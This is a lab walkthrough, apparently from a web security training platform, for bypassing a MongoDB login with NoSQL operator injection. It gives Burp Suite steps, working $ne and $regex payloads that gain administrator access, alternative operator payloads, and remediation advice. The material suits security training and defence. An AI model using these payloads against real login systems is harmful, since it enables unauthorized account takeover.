# Lab: Exploiting NoSQL Operator Injection to Bypass Authentication

**Difficulty:** APPRENTICE  
**Status:** Solved

## Objective

Exploit MongoDB operator injection in the login functionality to bypass authentication and log in as the `administrator` user.

## Credentials

```text
Username: wiener
Password: peter
```

## Steps

1. Log in using the provided credentials.
2. Navigate to **Proxy > HTTP history** in Burp Suite.
3. Right-click the `POST /login` request and send it to Burp Repeater.
4. Test MongoDB operators in the username parameter.

**Test 1 – `$ne` operator:**

Replace the username value:

```json
{"$ne":""}
```

The application accepts the injected operator and allows login.

**Test 2 – `$regex` operator:**

Replace the username value:

```json
{"$regex":"wien.*"}
```

The application also accepts the regex operator.

5. Test the password parameter by replacing its value with:

```json
{"$ne":""}
```

The query returns an unexpected number of records, indicating that multiple users have been selected.

6. Keep the password parameter as `{"$ne":""}` and change the username parameter to:

```json
{"$regex":"admin.*"}
```

7. Send the request. The application authenticates you as the administrator.
8. Right-click the response and select **Show response in browser**.
9. Copy the URL and open it in Burp Browser to complete the lab.

## Main Payloads

**Username – Not equal operator:**
```json
{"$ne":""}
```

**Username – Regular expression:**
```json
{"$regex":"wien.*"}
```

**Password – Not equal operator:**
```json
{"$ne":""}
```

**Administrator username matching:**
```json
{"$regex":"admin.*"}
```

## Alternative Payloads

Additional MongoDB operator variations for authorized authentication testing.

**1. `$ne` – Not Equal**
```json
{"$ne":null}
{"$ne":"invalid"}
{"$ne":""}
```

**2. `$regex` – Regular Expression**
```json
{"$regex":".*"}
{"$regex":"admin.*"}
{"$regex":"^admin"}
```

**3. `$gt` – Greater Than**
```json
{"$gt":""}
{"$gt":null}
```

**4. `$exists` – Field Existence**
```json
{"$exists":true}
```

**Note:** Alternative payloads are testing variations, not confirmed solutions for this lab. Their behavior depends on the application's query structure, data types, and operator handling.

## Key Findings

- **Database:** MongoDB
- **Vulnerability:** NoSQL Operator Injection
- **Operators Used:** `$ne`, `$regex`
- **Impact:** Authentication bypass and unauthorized administrator access.
- User-controlled input was interpreted as MongoDB query operators.

## Remediation

- Accept only expected string values for username and password.
- Reject user-supplied MongoDB operators and objects.
- Use safe query construction.
- Validate input types on the server side.
- Implement secure authentication and password verification.
- Apply least-privilege database permissions.
